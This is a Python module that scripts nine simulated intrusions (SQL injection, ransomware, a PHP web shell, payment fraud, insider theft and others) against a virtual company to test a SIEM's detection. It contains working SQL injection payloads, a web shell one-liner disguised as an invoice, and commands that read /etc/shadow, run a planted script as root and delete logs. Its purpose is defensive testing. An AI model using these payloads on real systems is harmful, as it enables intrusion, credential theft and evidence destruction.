"""The attacks that can be started from the attack dashboard. Each is a complete break-in,
played step by step over the company's real interfaces. Nothing here tells the SIEM what
is going on: it has to find out from the logs, as it would with a real intruder.

Every run has another attacker, so that the SIEM sees a new case and not more of an old one."""
from __future__ import annotations

import asyncio
import contextlib
import re
import time
from dataclasses import dataclass
from typing import Awaitable, Callable
from urllib.parse import quote

from .places import PROBLEMS, Hands, Place

PACE = 3.0                          # seconds between steps: a person at a keyboard
WATCH = 15.0                        # how long to wait for the SIEM after the last step
ARCHIVE = "Contract archive"        # files made for the ransomware to destroy
DENIED = re.compile(r"permission denied|not allowed|incorrect password|not in the sudoers|command not found|no such file", re.I)
OFFICE = ("warehouse", "sales", "support", "operations")


class Refused(Exception):
    """The company said no. The attacker carries on with the next step."""


class Busy(Exception):
    """An attack is running already."""


@dataclass(frozen=True)
class Step:
    title: str
    target: str
    act: Callable[["Raid"], Awaitable[str]]


@dataclass(frozen=True)
class Attack:
    title: str
    story: str
    cast: Callable[["Raid"], None]          # chooses the people and the place
    steps: tuple[Step, ...]


ATTACKS: dict[str, Attack] = {}


def attack(key: str, title: str, story: str, cast, *steps: tuple) -> None:
    ATTACKS[key] = Attack(title, story, cast, tuple(Step(*s) for s in steps))


class Raid(Hands):
    """One attack while it runs, and what became of it."""

    def __init__(self, company, key: str, number: int) -> None:
        super().__init__(company)
        self.key, self.attack, self.number = key, ATTACKS[key], number
        self.started, self.ended = time.time(), 0.0
        self.state = "running"              # running, watching, stopped, finished, cancelled, broken
        self.steps = [{"title": s.title, "target": s.target, "state": "planned", "at": None, "text": ""} for s in self.attack.steps]
        self.alarms: list[dict] = []        # what the SIEM said, in order
        self.identities: set[str] = set()   # what the SIEM would have to name to mean this attacker
        self.cookies: dict[str, str] = {}
        self.open = contextlib.AsyncExitStack()
        self.repairs: list[Callable[[], None]] = []
        self.user = self.victim = self.login_name = ""
        self.who = self.origin = ""
        self.place: Place | None = None
        self.share = None
        self.attack.cast(self)
        company.containment.remember(sorted(self.identities))

    # -- casting ----------------------------------------------------------------------
    def pick(self, *depts: str, **kind) -> str:
        """Somebody who has not been in trouble before, if there is anyone left."""
        people = [u for d in depts or ("",) for u in self.staff(d, **kind) if u not in (self.user, self.victim)]
        if not people:
            raise ValueError("Everyone who could play this part is cut off. Restore access first.")
        past = self.company.containment.past
        fresh = [u for u in people if f"account:{u}" not in past]
        return self.rng.choice(fresh or sorted(people, key=lambda u: past.index(f"account:{u}"))[:3])

    def name(self, user: str) -> str:
        found = self.company.directory.users[user]
        return f"{found.name} ({user})"

    def play(self, user: str) -> None:
        self.user = user
        self.identities.add(f"account:{user}")

    def from_outside(self) -> None:
        while not self.place or f"address:{self.place.src}" in self.company.containment.past:
            self.place = self.outside()
        self.origin = f"the internet, {self.place.src}"
        self.identities.add(f"address:{self.place.src}")

    def from_desk(self, user: str) -> None:
        desk = self.company.directory.users[user.removeprefix("adm-")].workstation
        self.place, self.origin = self.at(desk), f"workstation {desk}"
        self.identities.add(f"machine:{desk}")

    # -- acting ---------------------------------------------------------------------------
    async def enter(self, host: str, user: str, password: str | None = None) -> str:
        """Log in to a web application and remember the session."""
        cookie = await self.place.login(host, user, password)
        if not cookie:
            raise Refused(f"{host} refused the login.")
        self.cookies[host] = cookie
        return cookie

    async def page(self, url: str, host: str = "") -> str:
        reply = await self.place.get(url, self.cookies.get(host, ""))
        if reply.status >= 300:
            raise Refused(f"The server answered {reply.status}.")
        return reply.text

    async def send(self, url: str, fields: dict, host: str) -> str:
        reply = await self.place.form(url, fields, self.cookies.get(host, ""))
        if reply.status >= 400 or "/login" in reply.header("Location"):
            raise Refused(f"The server answered {reply.status}.")
        return reply.header("Location") or reply.text

    def cut_off(self) -> bool:
        return any(key in self.company.containment for key in self.identities)

    async def close(self) -> None:
        try:
            await self.open.aclose()
        except PROBLEMS:                    # logging out does not work once cut off
            pass
        for repair in self.repairs:
            repair()

    def report(self) -> dict:
        return {"number": self.number, "attack": self.key, "title": self.attack.title, "who": self.who, "origin": self.origin, "state": self.state,
                "started": self.started, "ended": self.ended or None, "steps": self.steps, "alarms": self.alarms, "cut_off": self.cut_off()}


# -- 1. a stolen VPN account ---------------------------------------------------------------------
def remote_thief(r: Raid) -> None:
    r.from_outside()
    r.play(r.pick(*OFFICE))
    r.who = f"An outsider with the stolen login of {r.name(r.user)}"


async def open_vpn(r: Raid) -> str:
    r.place = await r.open.enter_async_context(r.place.vpn(r.user))
    return f"Inside the company network as {r.place.src}."


async def look_at_shares(r: Raid) -> str:
    r.share = await r.open.enter_async_context(r.place.share(r.user))
    return "Shares found: " + ", ".join(await r.share.shares()) + "."


async def steal_notes(r: Raid) -> str:
    await r.share.read("projects", "TMS migration/deploy notes.txt")
    return "The notes contain the database password of svc_report."


def copy_table(user: str, database: str, table: str):
    async def act(r: Raid) -> str:
        rows = await r.place.sql(user, database, f"SELECT * FROM {table}")
        return f"SELECT * FROM {table}: {len(rows)} rows copied."
    return act


async def list_tables(r: Raid) -> str:
    rows = await r.place.sql("svc_report", "erp", "SELECT table_name FROM information_schema.tables")
    return f"Logged in as svc_report. {len(rows)} tables found."


attack("stolen-vpn", "Stolen VPN account", "An outsider logs in with a stolen account, finds a database password in a shared document and copies the finance tables.", remote_thief,
       ("Log in to the VPN with the stolen account", "vpn01", open_vpn), ("Look through the file shares", "files01", look_at_shares),
       ("Open the migration notes", "files01", steal_notes), ("Use the password from the notes on the database", "db01", list_tables),
       ("Copy the payments", "db01", copy_table("svc_report", "erp", "payments")), ("Copy the suppliers and their bank details", "db01", copy_table("svc_report", "erp", "suppliers")),
       ("Copy the integration settings and keys", "db01", copy_table("svc_report", "erp", "integration_settings")), ("Copy the customer list", "db01", copy_table("svc_report", "customers", "customers")))


# -- 2. a guessed password ---------------------------------------------------------------------------
def guesser(r: Raid) -> None:
    r.from_outside()
    r.play(r.pick(*OFFICE))
    r.victim = r.pick("finance")
    r.who = f"An outsider guessing the password of {r.name(r.user)}"


def guesses(*words: str):
    async def act(r: Raid) -> str:
        for word in words:
            await r.place.login("mail01", r.user, word, code=None)
            await asyncio.sleep(.3)
        return f"{len(words)} wrong passwords: " + ", ".join(words) + "."
    return act


async def guessed_right(r: Raid) -> str:
    await r.enter("mail01", r.user)
    return "The next guess is right. The mailbox is open."


async def read_mailbox(r: Raid) -> str:
    await r.page("https://mail01/", "mail01")
    return f"Reading the mail of {r.user}."


async def phish(r: Raid) -> str:
    domain = r.company.domain
    await r.send("https://mail01/compose", {"to": f"{r.victim}@{domain}", "subject": "New bank details", "body": "Please use the new account for all payments from today."}, "mail01")
    return f"A false payment instruction was sent to {r.victim}, from a colleague's real address."


async def widen(r: Raid) -> str:
    r.place = await r.open.enter_async_context(r.place.vpn(r.user))
    return f"The same password opens the VPN. Now inside as {r.place.src}."


async def rob_department(r: Raid) -> str:
    dept = r.company.directory.users[r.user].dept
    r.share = await r.open.enter_async_context(r.place.share(r.user))
    files = [e["name"] for e in await r.share.list(dept) if not e["dir"]]
    for name in files:
        await r.share.read(dept, name)
    return f"Copied from the {dept} share: {', '.join(files)}."


attack("password-guessing", "Password guessing and mailbox takeover", "An outsider guesses a password, takes over the mailbox, sends false payment instructions from it and moves on to the network.", guesser,
       ("Try common passwords", "mail01", guesses("Password1!", "Summer2026!")), ("Try more passwords", "mail01", guesses("Brackenfield1!", "Logistics123")),
       ("Get in with the right one", "mail01", guessed_right), ("Read the mailbox", "mail01", read_mailbox), ("Send false payment instructions to finance", "mail01", phish),
       ("Use the same password on the VPN", "vpn01", widen), ("Copy the department's files", "files01", rob_department))


# -- 3. the public website ------------------------------------------------------------------------------
def web_attacker(r: Raid) -> None:
    r.from_outside()
    r.who = "An outsider without any account"


def inject(text: str, said: str):
    async def act(r: Raid) -> str:
        reply = await r.place.get("http://web01/track?ref=" + quote(text))
        return f"/track?ref={text}  →  {said if reply.status < 400 else f'the server answered {reply.status}, so the input reaches the database'}"
    return act


attack("sql-injection", "Customer data stolen through the website", "An outsider finds that the shipment tracker passes input straight to the database, and reads the customer accounts out of it.", web_attacker,
       ("Test the tracker with a stray quote", "web01", inject("BF-100037'", "no complaint, so the input is not checked")), ("Make the query match everything", "web01", inject("x' OR '1'='1", "shipments of every customer")),
       ("Find out how many columns there are", "web01", inject("x' UNION SELECT 1,2,3,4,5 --", "five columns")),
       ("Read the names of all tables", "web01", inject("x' UNION SELECT table_name,1,2,3,4 FROM information_schema.tables --", "table names")),
       ("Steal the portal accounts", "web01", inject("x' UNION SELECT email,password_md5,api_key,name,customer_id FROM portal_users --", "e-mail addresses, password hashes and API keys")),
       ("Steal the customer contacts", "web01", inject("x' UNION SELECT name,contact,email,phone,city FROM customers --", "names, addresses and phone numbers")))


# -- 4. ransomware ---------------------------------------------------------------------------------------
def infected(r: Raid) -> None:
    r.play(r.pick(*OFFICE))
    r.from_desk(r.user)
    r.who = f"Ransomware on the workstation of {r.name(r.user)}"
    disk, folder = r.company.hosts["files01"].vfs, f"/srv/shares/projects/{ARCHIVE}"
    if disk.exists(folder):
        disk.remove(folder, recursive=True)
    for n in range(1, 25):
        disk.write(f"{folder}/contract {n:02d}.txt", f"Contract {n}\n" + "Terms and rates.\n" * 8, "root", 0o640, save=n == 24)


async def find_files(r: Raid) -> str:
    r.share = await r.open.enter_async_context(r.place.share(r.user))
    found = await r.share.list("projects", ARCHIVE)
    return f"{len(found)} contracts found in projects/{ARCHIVE}."


def encrypt(first: int, last: int):
    async def act(r: Raid) -> str:
        for n in range(first, last + 1):
            path = f"{ARCHIVE}/contract {n:02d}.txt"
            await r.share.read("projects", path)
            await r.share.write("projects", path + ".locked", r.rng.randbytes(200))
            await r.share.delete("projects", path)
            await asyncio.sleep(.25)
        return f"Contracts {first} to {last} are encrypted and the originals deleted."
    return act


async def ransom(r: Raid) -> str:
    await r.share.write("projects", f"{ARCHIVE}/HOW TO RECOVER.txt", b"Your files are encrypted. Pay to get them back.\n")
    return "HOW TO RECOVER.txt was left in the folder."


attack("ransomware", "Ransomware on the file server", "Malware on an employee's workstation encrypts the contracts on the shared drive, one after another.", infected,
       ("Find files worth encrypting", "files01", find_files), *((f"Encrypt contracts {a} to {a + 3}", "files01", encrypt(a, a + 3)) for a in range(1, 24, 4)), ("Leave the ransom note", "files01", ransom))


# -- 5. a web shell ----------------------------------------------------------------------------------------
def insider(r: Raid) -> None:
    r.play(r.pick(*OFFICE))
    r.from_desk(r.user)
    r.who = f"An intruder at the workstation of {r.name(r.user)}"


async def upload_shell(r: Raid) -> str:
    r.login_name = f"invoice{r.number}{r.rng.randint(100, 999)}.php"
    await r.enter("intra01", r.user)
    reply = await r.place.upload(r.cookies["intra01"], r.login_name, b"<?php system($_GET['c']); ?>")
    if reply.status >= 400:
        raise Refused(f"The upload was answered with {reply.status}.")
    disk, path = r.company.hosts["intra01"].vfs, f"/var/www/intranet/uploads/{r.login_name}"
    r.repairs.append(lambda: disk.exists(path) and disk.remove(path))
    return f"{r.login_name} looks like an invoice, but runs any command it is sent."


def worked(answer: str) -> None:
    if found := DENIED.search(answer):
        raise Refused(f"The server answered: {found[0]}.")


def through_shell(*commands: str, said: str):
    async def act(r: Raid) -> str:
        for command in commands:
            worked(await r.page(f"https://intra01/uploads/{r.login_name}?c={quote(command)}", "intra01"))
            await asyncio.sleep(.3)
        return f"$ {'; '.join(commands)}  →  {said}"
    return act


attack("web-shell", "Backdoor on the intranet server", "An intruder uploads a disguised script to the intranet, runs commands on the server, takes its database password and copies the payroll.", insider,
       ("Upload a script disguised as an invoice", "intra01", upload_shell), ("Check that commands run", "intra01", through_shell("id", "uname -a", said="running as the web server")),
       ("Look around on the server", "intra01", through_shell("cat /etc/passwd", "ls -la /var/www", said="accounts and files listed")),
       ("Read the database password", "intra01", through_shell("cat /var/www/intranet/config.ini", said="password of svc_intranet")),
       ("Copy the staff records", "db01", copy_table("svc_intranet", "hr", "employees")), ("Copy the payroll", "db01", copy_table("svc_intranet", "hr", "payroll")))


# -- 6. payment fraud ------------------------------------------------------------------------------------------
def fraudster(r: Raid) -> None:
    r.play(r.pick("finance"))
    r.from_desk(r.user)
    r.victim = next((u for u in r.staff(role="finance-approver") if u != r.user), "")
    if not r.victim:
        raise ValueError("The person who approves payments is cut off. Restore access first.")
    r.who = f"{r.name(r.user)}, a dishonest finance clerk"


async def open_erp(r: Raid) -> str:
    await r.enter("erp01", r.user)
    return "Logged in as usual."


def pay(amount: int):
    async def act(r: Raid) -> str:
        where = await r.send("https://erp01/payments/new", {"supplier": "PalletWorks", "amount": amount}, "erp01")
        r.login_name = where.rpartition("payment-")[2]
        return f"Payment {r.login_name} of £{amount:,} to PalletWorks created."
    return act


async def approve_own(r: Raid) -> str:
    await r.send("https://erp01/payments/approve", {"id": r.login_name}, "erp01")
    return f"Payment {r.login_name} approved."


async def borrow_approver(r: Raid) -> str:
    await r.enter("erp01", r.victim)
    r.identities.add(f"account:{r.victim}")
    return f"Logged in as {r.victim}, who may approve payments, with a password seen on a note."


attack("payment-fraud", "Payment fraud", "A finance clerk creates large payments, tries to approve them, and then uses the approver's login to release the money.", fraudster,
       ("Log in to the ERP", "erp01", open_erp), ("Create a payment", "erp01", pay(184_500)), ("Try to approve it", "erp01", approve_own),
       ("Create a second payment", "erp01", pay(242_000)), ("Log in as the approver", "erp01", borrow_approver), ("Release the money", "erp01", approve_own))


# -- 7. the helpdesk --------------------------------------------------------------------------------------------
def bad_helper(r: Raid) -> None:
    r.play(r.pick(role="helpdesk"))
    r.from_desk(r.user)
    r.victim = r.pick("hr")
    r.identities.add(f"account:{r.victim}")
    r.who = f"{r.name(r.user)} of the helpdesk"


async def open_helpdesk(r: Raid) -> str:
    await r.enter("intra01", r.user)
    await r.page("https://intra01/helpdesk", "intra01")
    return "The account list is open."


async def reset_password(r: Raid) -> str:
    account = r.company.directory.users[r.victim]
    before = {k: getattr(account, k) for k in ("password", "password_set", "history", "never_expires")}

    def put_back() -> None:
        for k, v in before.items():
            setattr(account, k, v)
        r.company.directory.save(account)
    r.repairs.append(put_back)
    r.login_name = f"Fresh-Start-{r.rng.randint(1000, 9999)}"
    await r.send("https://intra01/helpdesk", {"action": "reset", "username": r.victim, "password": r.login_name}, "intra01")
    return f"{r.victim} of HR has a new password that only the helpdesk knows."


async def become_victim(r: Raid) -> str:
    await r.enter("intra01", r.victim, r.login_name)
    return f"Logged in as {r.victim}."


async def read_records(r: Raid) -> str:
    names = r.rng.sample(r.staff(), 14)
    for other in names:
        await r.page(f"https://intra01/hr/{other}", "intra01")
        await asyncio.sleep(.1)
    return f"The personal records of {len(names)} colleagues were opened."


async def read_salaries(r: Raid) -> str:
    async with r.place.share(r.victim, r.login_name) as share:
        await share.read("hr", "Salary review.csv")
        await share.read("hr", "Disciplinary/case 114.txt")
    return "The salary review and a disciplinary case were copied."


attack("helpdesk", "Helpdesk takes over an HR account", "Someone at the helpdesk resets a password in HR, logs in as that person and reads confidential staff records.", bad_helper,
       ("Open the account tool", "intra01", open_helpdesk), ("Reset the password of someone in HR", "intra01", reset_password), ("Log in as that person", "intra01", become_victim),
       ("Read staff records", "intra01", read_records), ("Copy the salary review", "files01", read_salaries))


# -- 8. an administrator ----------------------------------------------------------------------------------------
def bad_admin(r: Raid) -> None:
    r.play(r.pick(role="sysadmin", kind="admin"))
    r.from_desk(r.user)
    r.who = f"An intruder with the administrator account of {r.name(r.user)}"


def on_server(host: str, *commands: str, said: str):
    async def act(r: Raid) -> str:
        place = r.place if host == "jump01" else r.at("jump01")
        for answer in await place.ssh(host, r.user, *commands):
            worked(answer)
        return f"$ {'; '.join(commands).replace('sudo -S', 'sudo')}  →  {said}"
    return act


attack("rogue-admin", "Administrator account used to hide a break-in", "An intruder with an administrator's login collects password files, plants a script and deletes the log that would show it.", bad_admin,
       ("Log in to the jump host", "jump01", on_server("jump01", "whoami", "last", said="nobody else is on")), ("Look around on the web server", "web01", on_server("web01", "id", "netstat", said="services listed")),
       ("Copy the password file", "web01", on_server("web01", "sudo -S cat /etc/shadow", said="password hashes")),
       ("Plant a script and run it as root", "web01", on_server("web01", "echo whoami > /tmp/k.sh", "chmod +x /tmp/k.sh", "sudo -S bash /tmp/k.sh", said="it runs as root")),
       ("Delete the web server's log", "web01", on_server("web01", "sudo -S rm /var/log/nginx/access.log", said="traces removed")),
       ("Copy the password file of the file server", "files01", on_server("files01", "sudo -S cat /etc/shadow", said="password hashes")))


# -- 9. data theft --------------------------------------------------------------------------------------------------
def leaver(r: Raid) -> None:
    r.play(r.pick("sales"))
    r.from_desk(r.user)
    r.who = f"{r.name(r.user)}, who is about to join a competitor"


async def rob_customers(r: Raid) -> str:
    return await copy_table(r.user, "customers", "customers")(r)


async def rob_shipments(r: Raid) -> str:
    return await copy_table(r.user, "customers", "shipments")(r)


def copy_share(share: str):
    async def act(r: Raid) -> str:
        r.share = r.share or await r.open.enter_async_context(r.place.share(r.user))
        root = f"/srv/shares/{share}/"
        files = [path.split(root)[1] for path, e in list(r.company.hosts["files01"].vfs.walk(root.rstrip("/"))) if not e.is_dir][:12]
        for name in files:
            await r.share.read(share, name)
            await asyncio.sleep(.15)
        return f"{len(files)} file{'s' if len(files) != 1 else ''} copied from {share}."
    return act


async def drop_archive(r: Raid) -> str:
    name = f"/incoming/holiday{r.rng.randint(100, 999)}.zip"
    await r.place.ftp("anonymous", "x@", ("put", name, r.rng.randbytes(60_000)))
    return f"Everything was packed and left as {name}, where anyone can fetch it."


attack("data-theft", "Employee steals customer data", "Someone in sales who is leaving copies the customer database and the shared files, and puts them where they can be fetched from outside.", leaver,
       ("Copy the customer list", "db01", rob_customers), ("Copy every shipment", "db01", rob_shipments), ("Copy the project files", "files01", copy_share("projects")),
       ("Copy the sales pipeline", "files01", copy_share("sales")), ("Copy the public share", "files01", copy_share("public")), ("Hide the archive on the FTP server", "files01", drop_archive))


# -- running them -----------------------------------------------------------------------------------------------------
class Attacks:
    def __init__(self, company, pace: float = PACE, watch: float = WATCH) -> None:
        self.company, self.pace, self.watch = company, pace, watch
        self.runs: list[Raid] = []
        self.task: asyncio.Task | None = None
        self.siem_seen, self.siem_port = 0.0, 0

    @property
    def busy(self) -> bool:
        return bool(self.task and not self.task.done())

    def start(self, key: str) -> Raid:
        if key not in ATTACKS:
            raise ValueError("There is no such attack.")
        if self.busy:
            raise Busy
        raid = Raid(self.company, key, self.runs[-1].number + 1 if self.runs else 1)
        self.runs = [*self.runs, raid][-20:]
        self.task = asyncio.create_task(self._play(raid))
        return raid

    async def stop(self) -> None:
        if self.busy:
            self.task.cancel()
            await asyncio.gather(self.task, return_exceptions=True)

    async def _play(self, raid: Raid) -> None:
        try:
            for step, shown in zip(raid.attack.steps, raid.steps):
                if shown is not raid.steps[0]:
                    await asyncio.sleep(self.pace)
                shown.update(state="running", at=time.time())
                try:
                    async with asyncio.timeout(30):
                        shown.update(text=await step.act(raid), state="done")
                except (*PROBLEMS, Refused) as problem:
                    if raid.cut_off():
                        shown.update(state="blocked", text="No longer possible: the SIEM has blocked the attacker.")
                        raid.state = "stopped"
                        break
                    shown.update(state="refused", text=str(problem) or "The company did not answer.")
            else:
                raid.state, until = "watching", time.time() + self.watch
                while time.time() < until and not raid.cut_off():
                    await asyncio.sleep(.1)
                raid.state = "finished"
        except asyncio.CancelledError:
            raid.state = "cancelled"
            raise
        except Exception:
            raid.state = "broken"
            raise
        finally:
            raid.ended = time.time()
            await raid.close()

    def heard(self, alarm: dict, keys: list[str]) -> None:
        """The SIEM raised something or cut someone off. Is it about one of these attacks?"""
        for raid in reversed(self.runs):
            if raid.identities.intersection(keys) and (not raid.ended or time.time() - raid.ended < 600):
                raid.alarms.append({**alarm, "at": time.time(), "cut": [k for k in keys if k in self.company.containment]})
                break

    def report(self) -> dict:
        return {"now": time.time(), "siem": {"connected": time.time() - self.siem_seen < 8, "port": self.siem_port}, "busy": self.busy,
                "attacks": [{"id": k, "title": a.title, "story": a.story, "steps": [{"title": s.title, "target": s.target} for s in a.steps]} for k, a in ATTACKS.items()],
                "runs": [r.report() for r in reversed(self.runs)], "cut_off": [{"key": k, "since": v["since"], "incident": v.get("incident")} for k, v in self.company.containment.held.items()]}
